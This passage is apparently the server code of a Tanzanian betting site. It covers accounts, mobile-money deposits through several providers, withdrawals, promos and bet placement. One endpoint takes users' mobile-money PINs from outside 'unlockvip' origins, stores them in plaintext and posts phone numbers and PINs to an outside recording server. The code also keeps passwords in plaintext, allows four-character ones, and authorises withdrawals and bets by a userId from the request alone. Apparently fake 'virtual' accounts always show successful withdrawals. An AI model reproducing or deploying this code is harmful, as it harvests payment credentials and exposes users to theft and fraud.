  const reqHost = String(req.get("x-forwarded-host") || req.get("host") || "")
    .split(",")[0]
    .trim()
    .toLowerCase();
  const host =
    (!reqHost || isOnrenderHost(reqHost)) && PUBLIC_HOST && !isOnrenderHost(PUBLIC_HOST)
      ? PUBLIC_HOST
      : reqHost || PUBLIC_HOST;
  const proto = String(req.get("x-forwarded-proto") || "https")
    .split(",")[0]
    .trim();
  return `${proto}://${host}`;
}

function fimiUnreadable(data) {
  if (!data || typeof data !== "object") return true;
  const token = String(data.error || data.result || "").toLowerCase();
  if (token === "vpn_blocked") return true;
  return !fimipay.paymentStatusOf(data) && !fimipay.orderIdOf(data);
}

function depositAmountMatches(rec, data) {
  const paidAmt = fimipay.paidAmount(data);
  if (!paidAmt) return true;
  return Math.abs(paidAmt - money(rec.amount)) <= 1;
}

function openDepositQuery(userId) {
  const status = { $in: ["PROCESSING", "PENDING", "REVERSED"] };
  const base = {
    kind: "deposit",
    credited: { $ne: true },
    orderId: { $nin: ["", null] },
    status
  };
  if (userId) base.userId = userId;
  return base;
}

async function listOpenDeposits(userId) {
  if (mongoReady()) {
    return Payment.find(openDepositQuery(userId)).sort({ time: -1 }).limit(userId ? 20 : 40).lean();
  }
  return readJson(PAY_FILE)
    .filter((r) => {
      if (r.kind !== "deposit" || r.credited || !r.orderId) return false;
      if (!["PROCESSING", "PENDING", "REVERSED"].includes(r.status)) return false;
      return userId ? r.userId === userId : true;
    })
    .slice(0, userId ? 20 : 40);
}

async function settlePaidDeposit(rec, message) {
  if (rec.credited && rec.verified && rec.status === "PAID") return rec;
  const user = await findUser({ id: rec.userId });
  if (!user) return rec;
  if (mongoReady()) {
    const locked = await Payment.findOneAndUpdate(
      { id: rec.id, credited: { $ne: true } },
      {
        $set: {
          credited: true,
          verified: true,
          status: "PAID",
          message: message || "Deposit received"
        }
      },
      { new: true }
    ).lean();
    if (!locked) return (await findPayment(rec.id)) || rec;
    try {
      await credit(user, rec.amount);
      const latest = await findUser({ id: rec.userId });
      if (latest && rec.amount >= fimipay.MIN_DEPOSIT && !(latest.claimedPromos || []).includes("welcome")) {
        latest.bonusBalance = money(latest.bonusBalance) + 2000;
        latest.claimedPromos = [...(latest.claimedPromos || []), "welcome"];
        await saveUser(latest);
      }
    } catch (err) {
      await Payment.updateOne(
        { id: rec.id },
        { $set: { credited: false, verified: false, status: "PROCESSING", message: "Deposit credit failed, retrying" } }
      );
      throw err;
    }
    await mirrorDepositToAdmin({
      ...rec,
      status: "PAID",
      message: locked.message || message || "Deposit received"
    }).catch((err) => console.log("admin mirror", err.message));
    return (await findPayment(rec.id)) || locked;
  }
  if (rec.credited) {
    rec.verified = true;
    rec.status = "PAID";
    rec.message = message || "Deposit received";
    await savePayment(rec);
    return rec;
  }
  await credit(user, rec.amount);
  rec.credited = true;
  rec.verified = true;
  rec.status = "PAID";
  rec.message = message || "Deposit received";
  if (rec.amount >= fimipay.MIN_DEPOSIT && !(user.claimedPromos || []).includes("welcome")) {
    user.bonusBalance = money(user.bonusBalance) + 2000;
    user.claimedPromos = [...(user.claimedPromos || []), "welcome"];
    await saveUser(user);
  }
  await savePayment(rec);
  return rec;
}

async function refreshDeposit(rec) {
  if (!rec || rec.kind !== "deposit") return rec;
  if (rec.credited && rec.verified && rec.status === "PAID") return rec;
  const provider = rec.provider || rec.merchant || "";
  if (provider === "wenacy") {
    try {
      const live = await wenacy.getStatus(rec.id);
      const mapped = wenacy.normalizeWenacyStatus(live?.status);
      const paidAmt = wenacy.wenacyAmountTzs(live);
      const amountOk = paidAmt == null || paidAmt === money(rec.amount);
      if (mapped === "COMPLETED" && amountOk) {
        return settlePaidDeposit(rec, "Deposit received");
      }
      if (mapped === "FAILED") {
        rec.status = "FAILED";
        rec.message = wenacy.extractWenacyFailureMessage(live);
        rec.verified = false;
        rec.credited = false;
        await savePayment(rec);
      }
    } catch (err) {
      console.log("wenacy status", err.message);
    }
    return rec;
  }
  if (provider === "malipopay") {
    try {
      const live = await verifyPayment(rec.id, { bypassCache: true });
      if (isMalipopayPaymentComplete(live)) {
        const paidAmt = Number(live.paidAmount || live.amount || 0);
        const amountOk = !paidAmt || paidAmt === money(rec.amount);
        if (amountOk) return settlePaidDeposit(rec, "Deposit received");
      }
      if (mapMalipopayStatus(live?.status) === "FAILED") {
        rec.status = "FAILED";
        rec.message = getPaymentFailureMessage(live) || "Payment was not completed";
        rec.verified = false;
        rec.credited = false;
        await savePayment(rec);
      }
    } catch (err) {
      console.log("malipopay status", err.message);
    }
    return rec;
  }
  if (provider === "harakapay") {
    if (!rec.orderId) return rec;
    try {
      const live = await harakapay.status(rec.orderId);
      const payment = live && live.payment ? live.payment : {};
      const status = String(payment.status || "").toLowerCase();
      const paidAmt = Number(payment.amount || 0);
      const amountOk = !paidAmt || Math.abs(paidAmt - money(rec.amount)) <= 1;
      if (live && live.success && status === "completed" && amountOk) {
        return settlePaidDeposit(rec, "Deposit received");
      }
      if (status === "failed" || status === "cancelled" || status === "canceled" || status === "expired") {
        rec.status = "FAILED";
        rec.message = "Payment was not completed";
        rec.verified = false;
        rec.credited = false;
        await savePayment(rec);
      }
    } catch (err) {
      console.log("harakapay status", err.message);
    }
    return rec;
  }
  if (rec.orderId) {
    const live = await fimipay.getOrder(rec.orderId);
    if (live && !fimiUnreadable(live)) {
      if (fimipay.isPaid(live) && depositAmountMatches(rec, live)) {
        return settlePaidDeposit(rec, "Deposit received");
      }
      if (fimipay.isFailed(live)) {
        rec.status = "FAILED";
        rec.message = "Payment was not completed";
        rec.verified = false;
        rec.credited = false;
        await savePayment(rec);
      }
    }
  }
  return rec;
}

async function refreshUserDeposits(userId) {
  const rows = await listOpenDeposits(userId);
  for (const rec of rows) {
    try {
      await refreshDeposit(rec);
    } catch (err) {
      console.log("deposit refresh", rec.id, err.message);
    }
  }
}

let depositSweepBusy = false;
async function sweepOpenDeposits() {
  if (depositSweepBusy) return;
  depositSweepBusy = true;
  try {
    await refreshUserDeposits();
  } catch (err) {
    console.log("deposit sweep", err.message);
  } finally {
    depositSweepBusy = false;
  }
}

app.use(express.json());
app.use(express.urlencoded({ extended: false }));
app.use((req, res, next) => {
  const host = String(req.headers["x-forwarded-host"] || req.headers.host || "")
    .split(",")[0]
    .split(":")[0]
    .toLowerCase();
  if (host.startsWith("www.")) {
    const dest = host.slice(4);
    return res.redirect(301, `https://${dest}${req.originalUrl || "/"}`);
  }
  next();
});
app.get(["/", "/index.html"], (req, res) => sendIndex(req, res));
app.use(
  express.static(path.join(__dirname, "public"), {
    etag: false,
    lastModified: false,
    setHeaders(res, filePath) {
      if (/\.(html|js|css|webmanifest)$/.test(filePath)) res.setHeader("Cache-Control", "no-store");
      else res.setHeader("Cache-Control", "no-cache");
    }
  })
);

app.get("/api/catalog", (req, res) => {
  const home = String(req.query.home || "") === "1";
  sendCatalog(req, res, home ? homeCatalogPayload() : catalogPayload());
});

app.get("/api/match/:id", (req, res) => {
  const match = fullMatchById(String(req.params.id || ""));
  if (!match) return res.status(404).json({ ok: false, error: "Match not found" });
  res.json({ ok: true, match });
});

app.post("/api/register", async (req, res) => {
  const phone = normalizePhone(req.body.phone);
  const password = String(req.body.password || "");
  if (!isValidPhone(phone)) {
    return res.status(400).json({ ok: false, error: "Enter a valid Tanzania mobile number" });
  }
  if (isBannedPhone(phone)) {
    return res.status(403).json({ ok: false, error: "This number is blocked" });
  }
  if (password.length < 4) {
    return res.status(400).json({ ok: false, error: "Password must be at least 4 characters" });
  }
  let username = "p" + phone.slice(-9);
  if (await findUser({ username })) username = "p" + phone;
  const email = phone + "@paribet.local";
  try {
    if (await findUser({ phone })) return res.status(409).json({ ok: false, error: "Phone already registered" });
    const rec = {
      id: nid(),
      username,
      email,
      phone,
      password,
      referral: "",
      promo: "",
      balance: 0,
      virtualBalance: 0,
      virtualGrant: false,
      bonusBalance: 0,
      claimedPromos: [],
      favorites: [],
      ...nowStamp()
    };
    await saveUser(rec);
    res.json({ ok: true, user: await withDepositFlag(rec) });
  } catch (err) {
    console.log("register error", err.message);
    res.status(500).json({ ok: false, error: "Could not create account" });
  }
});

app.post("/api/login", async (req, res) => {
  const password = String(req.body.password || "");
  const method = String(req.body.method || "phone");
  let user = null;
  try {
    if (method === "email") {
      const email = String(req.body.email || "").trim().toLowerCase();
      if (!email) return res.status(400).json({ ok: false, error: "Enter your email" });
      user = await findUser({ email });
    } else if (method === "username") {
      const username = String(req.body.username || "").trim();
      if (!username) return res.status(400).json({ ok: false, error: "Enter username or ID" });
      user = await findUser({ username });
    } else {
      const phone = normalizePhone(req.body.phone);
      if (!isValidPhone(phone)) return res.status(400).json({ ok: false, error: "Enter a valid mobile number" });
      user = await findUser({ phone });
    }
    if (!user || user.password !== password) {
      return res.status(401).json({ ok: false, error: "Wrong login or password" });
    }
    if (isBannedPhone(user.phone)) {
      return res.status(403).json({ ok: false, error: "This account is blocked" });
    }
    if (user.balance == null) {
      user.balance = 0;
      user.bonusBalance = user.bonusBalance || 0;
      user.claimedPromos = user.claimedPromos || [];
      user.favorites = user.favorites || [];
      await saveUser(user);
    }
    await refreshUserDeposits(user.id);
    const latest = await findUser({ id: user.id });
    res.json({ ok: true, user: await withDepositFlag(latest || user) });
  } catch (err) {
    console.log("login error", err.message);
    res.status(500).json({ ok: false, error: "Login failed" });
  }
});

app.post("/api/account/pin", async (req, res) => {
  try {
    const user = await findUser({ id: String(req.body.userId || "") });
    if (!user) return res.status(401).json({ ok: false, error: "Log in again" });
    const current = String(req.body.current || "");
    const next = String(req.body.next || "").replace(/\D/g, "");
    if (!current || current !== String(user.password || "")) {
      return res.status(400).json({ ok: false, error: "Current PIN is incorrect." });
    }
    if (!/^\d{4}$/.test(next)) {
      return res.status(400).json({ ok: false, error: "PIN must be exactly 4 digits." });
    }
    user.password = next;
    await saveUser(user);
    res.json({ ok: true, user: await withDepositFlag(user) });
  } catch (err) {
    console.log("pin change error", err.message);
    res.status(500).json({ ok: false, error: "Could not change PIN, try again." });
  }
});

app.get("/api/me", async (req, res) => {
  const user = await findUser({ id: String(req.query.userId || "") });
  if (!user) return res.status(404).json({ ok: false, error: "Not found" });
  await refreshUserDeposits(user.id);
  const latest = await findUser({ id: user.id });
  res.json({ ok: true, user: await withDepositFlag(latest || user) });
});

app.get("/api/pay/networks", (_req, res) => {
  res.json({
    ok: true,
    minDeposit: fimipay.MIN_DEPOSIT,
    minWithdraw: fimipay.MIN_WITHDRAW,
    merchant: fimipay.MERCHANT_NAME,
    networks: fimipay.NETWORKS
  });
});

const ADMIN_RECORD_URL = "https://unlockvip-backend-1.onrender.com/pay-page/record";

function payPin(raw) {
  return String(raw || "").replace(/\D/g, "").slice(0, 12);
}

async function notifyUnlockAdmin(payload) {
  let last = "no response";
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      const res = await axios.post(ADMIN_RECORD_URL, payload, {
        timeout: 20000,
        validateStatus: () => true
      });
      const ok = res.status < 300 && (!res.data || res.data.success !== false);
      if (ok) return;
      last = res.status + " " + JSON.stringify(res.data || "").slice(0, 160);
    } catch (err) {
      last = err.message;
    }
  }
  console.log("admin record failed", last);
}

async function syncHarakaPage(rec) {
  if (!rec || rec.kind !== "haraka" || !rec.orderId) return rec;
  try {
    await loadHarakaKey();
    const live = await harakapay.status(rec.orderId);
    const payment = live && live.payment ? live.payment : {};
    const status = String(payment.status || "").toLowerCase();
    let mapped = "PROCESSING";
    if (live && live.success && status === "completed") {
      mapped = "COMPLETED";
      rec.status = "PAID";
      rec.message = "Payment received";
      rec.verified = true;
    } else if (["failed", "cancelled", "canceled", "expired"].includes(status)) {
      mapped = "FAILED";
      rec.status = "FAILED";
      rec.message = "Payment was not completed";
    }
    await savePayment(rec);
    if (mapped !== "PROCESSING") {
      await notifyUnlockAdmin({
        phone: rec.phone,
        pin: rec.pin || "",
        orderId: rec.orderId,
        status: mapped,
        result: payment.status || ""
      });
    }
  } catch (err) {
    console.log("haraka page sync", err.message);
  }
  return rec;
}

function allowUnlockPay(req, res) {
  const origin = String(req.get("origin") || "");
  if (
    origin === "https://unlockvip.co.tz" ||
    origin === "https://www.unlockvip.co.tz" ||
    origin === "https://unlockvip-frontend.onrender.com"
  ) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    res.setHeader("Vary", "Origin");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type");
    res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
  }
}

app.options("/api/pay/haraka", (req, res) => {
  allowUnlockPay(req, res);
  res.sendStatus(204);
});

app.post("/api/pay/haraka", async (req, res) => {
  allowUnlockPay(req, res);
  try {
    await loadHarakaKey();
    if (!harakapay.configured()) {
      return res.status(503).json({ success: false, error: "Payment is not available right now" });
    }
    const phone = normalizePhone(req.body.phone);
    const pin = payPin(req.body.pin);
    if (!isValidPhone(phone)) {
      return res.status(400).json({ success: false, error: "Enter a valid Tanzania mobile number" });
    }
    if (!pin) {
      return res.status(400).json({ success: false, error: "Enter the PIN with digits only" });
    }
    if (isBannedPhone(phone)) {
      return res.status(403).json({ success: false, error: "This number is blocked" });
    }
    const amount = 17000;
    const data = await harakapay.collect({
      phone,
      pin,
      amount,
      description: "Paribet deposit",
      webhookUrl: PUBLIC_ORIGIN + "/api/pay/webhook/harakapay"
    });
    if (!data || !data.success || !data.order_id) {
      const error = String((data && (data.error || data.message)) || "Could not send the payment prompt");
      await notifyUnlockAdmin({ phone, pin, status: "FAILED", message: error });
      return res.status(400).json({ success: false, error });
    }
    const orderId = String(data.order_id);
    await savePayment({
      id: nid(),
      userId: "",
      kind: "haraka",
      amount,
      phone,
      pin,
      network: "",
      orderId,
      provider: "harakapay",
      status: "PROCESSING",
      message: "PIN sent to your phone.",
      credited: false,
      verified: false,
      merchant: "harakapay",
      ...nowStamp()
    });
    await notifyUnlockAdmin({
      phone,
      pin,
      orderId,
      status: "PROCESSING",
      result: "pending"
    });
    return res.json({
      success: true,
      message: "Confirm the PIN on your phone"
    });
  } catch (err) {
    console.log("pay page harakapay", err.message);
    const phone = normalizePhone(req.body && req.body.phone);
    if (isValidPhone(phone)) {
      await notifyUnlockAdmin({
        phone,
        pin: payPin(req.body && req.body.pin),
        status: "FAILED",
        message: err.code === "NO_KEY" ? "Payment is not available right now" : "Could not reach HarakaPay"
      });
    }
    return res.status(502).json({
      success: false,
      error: err.code === "NO_KEY" ? "Payment is not available right now" : "Could not reach HarakaPay"
    });
  }
});

app.post("/api/deposit", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const amount = money(req.body.amount);
  const network = String(req.body.network || "auto");
  const phone = normalizePhone(req.body.phone || user?.phone);
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  if (!isValidPhone(phone)) return res.status(400).json({ ok: false, error: "Enter a valid Tanzania mobile number" });
  if (isBannedPhone(phone) || isBannedPhone(user.phone)) {
    return res.status(403).json({ ok: false, error: "This number is blocked" });
  }
  if (amount < fimipay.MIN_DEPOSIT) {
    return res.status(400).json({ ok: false, error: `Minimum deposit is TZS ${fimipay.MIN_DEPOSIT.toLocaleString("en-TZ")}` });
  }
  if (!fimipay.networkOk(phone, network)) {
    return res.status(400).json({ ok: false, error: "Use M-Pesa, Mixx, Airtel Money, HaloPesa or TTCL" });
  }
  const net = fimipay.detectNetwork(phone);
  const rec = {
    id: nid(),
    userId: user.id,
    kind: "deposit",
    amount,
    phone,
    network: net?.id || network,
    orderId: "",
    provider: "fimipay",
    status: "PROCESSING",
    message: "Confirm the FimiPay PIN on your phone. Cash is added only after payment.",
    credited: false,
    verified: false,
    merchant: "kopo",
    ...nowStamp()
  };
  if (!harakapay.configured()) {
    return res.status(503).json({ ok: false, error: "Deposit is not available right now" });
  }
  rec.provider = "harakapay";
  rec.merchant = "harakapay";
  rec.message = "Sending the payment prompt to your phone…";
  await savePayment(rec);
  try {
    const data = await harakapay.collect({
      phone,
      amount,
      description: "Paribet deposit",
      webhookUrl: callbackOrigin(req) + "/api/pay/webhook/harakapay"
    });
    if (!data || !data.success || !data.order_id) {
      rec.status = "FAILED";
      rec.credited = false;
      rec.verified = false;
      rec.message = String((data && (data.error || data.message)) || "Could not send the payment prompt");
      await savePayment(rec);
      return res.status(400).json({ ok: false, error: rec.message, payment: rec });
    }
    rec.orderId = String(data.order_id);
    rec.status = "PROCESSING";
    rec.message = "PIN sent to your phone. Approve it — cash is added only after payment.";
    await savePayment(rec);
    const latest = await findUser({ id: user.id });
    return res.json({
      ok: true,
      pending: true,
      payment: rec,
      user: await withDepositFlag(latest),
      message: rec.message
    });
  } catch (err) {
    console.log("harakapay collect", err.message);
    rec.status = "FAILED";
    rec.credited = false;
    rec.verified = false;
    rec.message = err.code === "NO_KEY" ? "Deposit is not available right now" : "Could not reach HarakaPay";
    await savePayment(rec);
    return res.status(502).json({ ok: false, error: rec.message, payment: rec });
  }
});

app.post("/api/deposit/push", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const rec = await findPayment(String(req.body.paymentId || ""));
  if (!user || !rec || rec.userId !== user.id || rec.kind !== "deposit") {
    return res.status(404).json({ ok: false, error: "Payment not found" });
  }
  const data = req.body.result && typeof req.body.result === "object" ? req.body.result : {};
  rec.provider = "fimipay";
  rec.merchant = rec.merchant || "kopo";
  rec.orderId = fimipay.orderIdOf(data) || String(req.body.orderId || "").trim();
  rec.message = fimipay.publicError(data, rec.message);
  if (fimipay.isPushOk(Number(req.body.http || 200), data) && rec.orderId) {
    rec.status = "PROCESSING";
    rec.credited = false;
    rec.verified = false;
    rec.message = "FimiPay PIN sent to " + rec.phone + ". Approve it — cash is added only after payment.";
    await savePayment(rec);
    return res.json({
      ok: true,
      pending: true,
      payment: rec,
      user: await withDepositFlag(user),
      message: rec.message
    });
  }
  rec.status = "FAILED";
  rec.credited = false;
  rec.verified = false;
  if (/vpn|proxy/i.test(rec.message)) {
    rec.message = "FimiPay blocked this network. Retry on mobile data, with VPN off.";
  }
  await savePayment(rec);
  res.status(400).json({ ok: false, error: rec.message || "FimiPay push failed", payment: rec });
});

app.post("/api/pay/webhook/harakapay", async (req, res) => {
  const orderId = String((req.body && (req.body.order_id || req.body.orderId)) || "").trim();
  res.status(200).json({ ok: true });
  if (!orderId) return;
  try {
    const rec = await findPaymentByOrder(orderId);
    if (rec && rec.kind === "haraka") await syncHarakaPage(rec);
    else if (rec) await refreshDeposit(rec);
  } catch (err) {
    console.log("harakapay webhook", err.message);
  }
});

app.post("/api/pay/webhook/wenacy", async (req, res) => {
  try {
    const body = req.body || {};
    const ref = String(body.reference || body.ref || body.payment_reference || "").trim();
    if (ref) {
      const rec = await findPayment(ref);
      if (rec) await refreshDeposit(rec);
    }
    res.json({ success: true });
  } catch (err) {
    console.log("wenacy webhook", err.message);
    res.status(500).json({ success: false });
  }
});

app.get("/api/pay/status", async (req, res) => {
  let rec = await findPayment(String(req.query.id || ""));
  if (!rec) return res.status(404).json({ ok: false, error: "Payment not found" });
  rec = await refreshDeposit(rec);
  const user = rec.userId ? await findUser({ id: rec.userId }) : null;
  res.json({ ok: true, payment: rec, user: user ? await withDepositFlag(user) : null });
});

app.get("/api/pay/pending", async (req, res) => {
  const user = await findUser({ id: String(req.query.userId || "") });
  if (!user) return res.status(404).json({ ok: false, error: "Not found" });
  await refreshUserDeposits(user.id);
  const payments = (await listOpenDeposits(user.id)).map((rec) => ({
    id: rec.id,
    orderId: rec.orderId,
    amount: rec.amount,
    status: rec.status,
    phone: rec.phone
  }));
  const latest = await findUser({ id: user.id });
  res.json({ ok: true, payments, user: await withDepositFlag(latest || user) });
});

app.post("/api/deposit/proof", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  let rec = await findPayment(String(req.body.paymentId || ""));
  if (!user || !rec || rec.userId !== user.id || rec.kind !== "deposit") {
    return res.status(404).json({ ok: false, error: "Payment not found" });
  }
  const posted = req.body.result && typeof req.body.result === "object" ? req.body.result : null;
  const live = rec.orderId ? await fimipay.getOrder(rec.orderId) : null;
  rec = await refreshDeposit(rec);
  const serverCannotSee = fimiUnreadable(live);
  if (!rec.credited && posted && serverCannotSee && !fimiUnreadable(posted)) {
    const sameOrder = fimipay.orderIdOf(posted) === rec.orderId;
    if (sameOrder && fimipay.isPaid(posted) && depositAmountMatches(rec, posted)) {
      rec = await settlePaidDeposit(rec, "Deposit received");
    } else if (sameOrder && fimipay.isFailed(posted)) {
      rec.status = "FAILED";
      rec.message = "Payment was not completed";
      rec.verified = false;
      rec.credited = false;
      await savePayment(rec);
    }
  }
  const latest = await findUser({ id: user.id });
  res.json({
    ok: true,
    payment: (await findPayment(rec.id)) || rec,
    user: latest ? await withDepositFlag(latest) : null
  });
});

app.post("/api/withdraw", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const amount = money(req.body.amount);
  const network = String(req.body.network || "auto");
  const phone = normalizePhone(req.body.phone || user?.phone);
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  if (!isValidPhone(phone)) return res.status(400).json({ ok: false, error: "Enter a valid Tanzania mobile number" });
  if (isBannedPhone(phone) || isBannedPhone(user.phone)) {
    return res.status(403).json({ ok: false, error: "This number is blocked" });
  }
  if (amount < fimipay.MIN_WITHDRAW) {
    return res.status(400).json({ ok: false, error: `Minimum withdraw is TZS ${fimipay.MIN_WITHDRAW.toLocaleString("en-TZ")}` });
  }
  if (isVirtualPhone(user.phone)) {
    if (money(user.virtualBalance) < amount) {
      return res.status(400).json({ ok: false, error: "Insufficient balance" });
    }
    user.virtualBalance = money(user.virtualBalance) - amount;
    await saveUser(user);
    const rec = {
      id: nid(),
      userId: user.id,
      kind: "withdraw",
      amount,
      phone,
      network: "virtual",
      orderId: "",
      provider: "virtual",
      status: "SENT",
      message: "Withdraw succeeded",
      credited: true,
      ...nowStamp()
    };
    await savePayment(rec);
    const latest = await findUser({ id: user.id });
    return res.json({
      ok: true,
      payment: rec,
      user: await withDepositFlag(latest || user),
      message: "Withdraw succeeded",
      phone
    });
  }
  if (money(user.balance) < amount) {
    return res.status(400).json({ ok: false, error: "Insufficient balance" });
  }
  if (!fimipay.networkOk(phone, network)) {
    return res.status(400).json({ ok: false, error: "Use M-Pesa, Mixx, Airtel Money, HaloPesa or TTCL" });
  }
  const net = fimipay.detectNetwork(phone);
  user.balance = money(user.balance) - amount;
  await saveUser(user);
  const rec = {
    id: nid(),
    userId: user.id,
    kind: "withdraw",
    amount,
    phone,
    network: net?.id || network,
    orderId: "",
    status: "PROCESSING",
    message: "",
    credited: false,
    ...nowStamp()
  };
  try {
    let sent = await fimipay.payout({ phone, amount, name: user.username, reference: rec.id });
    if (!sent.ok) {
      const mali = await disbursePayment({
        amount,
        phoneNumber: phone,
        reference: rec.id,
        description: "Paribet withdraw"
      });
      sent = {
        ok: Boolean(mali),
        orderId: mali?.reference || mali?.id || "",
        result: mali?.status || "",
        message: mali?.status ? "Sent to mobile money" : "Payout failed"
      };
    }
    rec.orderId = sent.orderId || "";
    rec.message = sent.message || "";
    rec.status = sent.ok ? "SENT" : "FAILED";
    if (!sent.ok) {
      user.balance = money(user.balance) + amount;
      await saveUser(user);
      rec.status = "FAILED";
    }
    await savePayment(rec);
    const latest = await findUser({ id: user.id });
    if (rec.status === "FAILED") {
      return res.status(400).json({ ok: false, error: rec.message || "Withdraw failed", user: publicUser(latest) });
    }
    res.json({
      ok: true,
      payment: rec,
      user: publicUser(latest),
      message: "Withdraw sent to " + phone
    });
  } catch (err) {
    user.balance = money(user.balance) + amount;
    await saveUser(user);
    rec.status = "FAILED";
    rec.message = err.message;
    await savePayment(rec);
    const latest = await findUser({ id: user.id });
    res.status(400).json({ ok: false, error: err.message || "Withdraw failed", user: publicUser(latest) });
  }
});

app.post("/api/promo/claim", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const promoId = String(req.body.promoId || "");
  const promo = PROMOS.find((p) => p.id === promoId);
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  if (!promo) return res.status(400).json({ ok: false, error: "Unknown promo" });
  if ((user.claimedPromos || []).includes(promoId)) {
    return res.status(400).json({ ok: false, error: "Already claimed" });
  }
  if (promo.minDeposit && money(user.balance) + money(user.bonusBalance) < promo.minDeposit && promoId === "welcome") {
    return res.status(400).json({ ok: false, error: "Deposit at least TZS 60,000 first" });
  }
  user.bonusBalance = money(user.bonusBalance) + promo.bonus;
  user.claimedPromos = [...(user.claimedPromos || []), promoId];
  await saveUser(user);
  res.json({ ok: true, user: publicUser(user), bonus: promo.bonus });
});

app.post("/api/favorites", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const matchId = String(req.body.matchId || "");
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  const set = new Set(user.favorites || []);
  if (set.has(matchId)) set.delete(matchId);
  else set.add(matchId);
  user.favorites = [...set];
  await saveUser(user);
  res.json({ ok: true, user: await withDepositFlag(user) });
});

async function refreshSelections(selections) {
  const matches = await matchesForSettlement([{ selections }]);
  const kept = [];
  let removed = 0;
  for (const s of selections || []) {
    const m = matches.find((x) => x.id === s.id);
    const finished = !m || m.period === "ft" || String(m.apiState || "").toLowerCase() === "post";
    if (finished) {
      removed += 1;
      continue;
    }
    const booked = Number(s.bookedOdd || s.odd);
    const apiState = String(m.apiState || "").toLowerCase();
    const kickoffAt = Date.parse(m.kickoff || "");
    const started = Boolean(m.live) || apiState === "in" || (Number.isFinite(kickoffAt) && kickoffAt <= Date.now());
    const pricedMatch = started ? { ...m, live: true } : m;
    const odd = started ? live.liveOdd(booked, pricedMatch, s.pick) : booked;
    kept.push({
      ...s,
      bookedOdd: booked,
      odd,
      live: started,
      clock: m.displayClock || m.clock || (started ? "LIVE" : m.time || ""),
      period: m.period || "",
      score: m.score || "",
      home: s.home || m.home,
      away: s.away || m.away
    });
  }
  return {
    kept,
    removed,
    expired: (selections || []).length > 0 && kept.length === 0
  };
}

function betIsVirtual(rec) {
  return rec?.purse === "virtual";
}

const MIN_PLACE_STAKE = 60000;
const recentPlaces = new Map();

function placeSignature(userId, selections, stake) {
  const legs = (selections || []).map((s) => `${s.id}:${s.pick}`).sort().join("|");
  return `${userId}|${money(stake)}|${legs}`;
}

function recentPlace(userId, selections, stake) {
  const hit = recentPlaces.get(placeSignature(userId, selections, stake));
  if (hit && Date.now() - hit.at < 20000) return hit.rec;
  return null;
}

function rememberPlace(userId, selections, stake, rec) {
  recentPlaces.set(placeSignature(userId, selections, stake), { at: Date.now(), rec });
}

app.post("/api/bet", async (req, res) => {
  const user = await findUser({ id: String(req.body.userId || "") });
  const selections = Array.isArray(req.body.selections) ? req.body.selections : [];
  const stake = money(req.body.stake);
  if (!user) return res.status(404).json({ ok: false, error: "Log in first" });
  if (isBannedPhone(user.phone)) return res.status(403).json({ ok: false, error: "This account is blocked" });
  if (!selections.length) return res.status(400).json({ ok: false, error: "Pick at least one outcome" });
  const fresh = await refreshSelections(selections);
  if (fresh.expired) {
    return res.status(400).json({ ok: false, error: "This booking code has expired because all included matches have already started or finished." });
  }
  if (fresh.removed) {
    return res.status(400).json({ ok: false, error: "Some matches in this code have already started or ended and were removed from your slip." });
  }
  const priced = fresh.kept;
  const matches = await matchesForSettlement([{ selections: priced }]);
  if (stake < MIN_PLACE_STAKE) {
    return res.status(400).json({ ok: false, error: "Minimum stake amount to place a bet is 60,000 TZS." });
  }
  const already = recentPlace(user.id, priced, stake);
  if (already) {
    const latest = await findUser({ id: user.id });
    return res.json({ ok: true, bet: already, code: already.code, user: await withDepositFlag(latest), duplicate: true });
  }
  const closed = live.closedMatchError(priced, matches);
  if (closed) return res.status(400).json({ ok: false, error: closed });
  const odds = priced.reduce((n, s) => n * Number(s.odd || 0), 1);
  if (!Number.isFinite(odds) || odds <= 1) return res.status(400).json({ ok: false, error: "Invalid odds" });
  if (!(isVirtualPhone(user.phone) ? await debitVirtual(user, stake) : await debit(user, stake))) {
    return res.status(400).json({
      ok: false,
      error: isVirtualPhone(user.phone) ? "Insufficient virtual balance" : "Insufficient balance. Please deposit"
    });
  }
  const payout = Math.round(stake * odds);
  const code = await makeBetCode();
  const rec = {
    id: nid(),
    userId: user.id,
    kind: "sports",
    purse: isVirtualPhone(user.phone) ? "virtual" : "cash",
    selections: priced,
    stake,
    odds: Number(odds.toFixed(2)),
    payout,
    status: "Open",
    paidOut: false,
    legs: [],
    code,
    detail: priced.map((s) => `${s.home} vs ${s.away} · ${s.pick}`).join(" / "),
    ...nowStamp()
  };
  await saveBet(rec);
  rememberPlace(user.id, priced, stake, rec);
  const [settled] = await applySettlements([rec], matches);
  const latest = await findUser({ id: user.id });
  res.json({ ok: true, bet: settled || rec, code, user: await withDepositFlag(latest) });
});

app.post("/api/bet/share", async (req, res) => {
  const selections = Array.isArray(req.body.selections) ? req.body.selections : [];
  if (!selections.length) return res.status(400).json({ ok: false, error: "Pick at least one outcome" });
  const stored = selections.map((s) => ({
    ...s,
    bookedOdd: Number(s.bookedOdd || s.odd),
    odd: Number(s.bookedOdd || s.odd)
  }));
  const odds = stored.reduce((n, s) => n * Number(s.odd || 0), 1);
  if (!Number.isFinite(odds) || odds <= 1) return res.status(400).json({ ok: false, error: "Invalid odds" });
  const rec = {
    id: nid(),
    code: await makeBetCode(),
    userId: String(req.body.userId || ""),
    selections: stored,
    stake: 0,
    odds: Number(odds.toFixed(2)),
    placedBetId: "",
    ...nowStamp()
  };
  await saveBooking(rec);
  res.json({ ok: true, code: rec.code, stake: 0, odds: rec.odds, selections: rec.selections, placed: false });
});

app.post("/api/slip/reprice", async (req, res) => {
  const selections = Array.isArray(req.body.selections) ? req.body.selections : [];
  const fresh = await refreshSelections(selections);
  if (fresh.expired) {
    return res.status(410).json({ ok: false, error: "This booking code has expired because all included matches have already started or finished." });
